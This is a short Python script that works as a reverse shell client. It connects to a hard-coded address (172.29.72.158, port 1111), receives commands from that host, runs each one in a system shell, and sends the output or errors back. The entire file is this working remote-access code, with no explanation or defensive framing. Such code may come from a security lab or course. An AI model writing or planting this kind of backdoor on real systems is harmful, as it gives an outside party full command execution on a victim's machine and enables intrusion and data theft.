#!/usr/bin/env python3
import socket
import subprocess
s = socket.socket()
port = 1111
try:
	s.connect(('172.29.72.158', port))
	while True:
		try:
			out = s.recv(4096).decode()
			if out == "":
				s.close()
				print("Connection Closed!")
				break
			else:
				result = subprocess.run(out, capture_output=True, text=True, shell=True)
				if result.stderr == '':
					if result.stdout == '':
						output = "Command executed successfully"
						s.send(output.encode())
					else:
						output = result.stdout
						s.send(output.encode())
				else:
					error = result.stderr
					s.send(error.encode())
		except:
			print("Connection Closed!")
			break
except Exception as e:
	s.close()
	print("Server down!")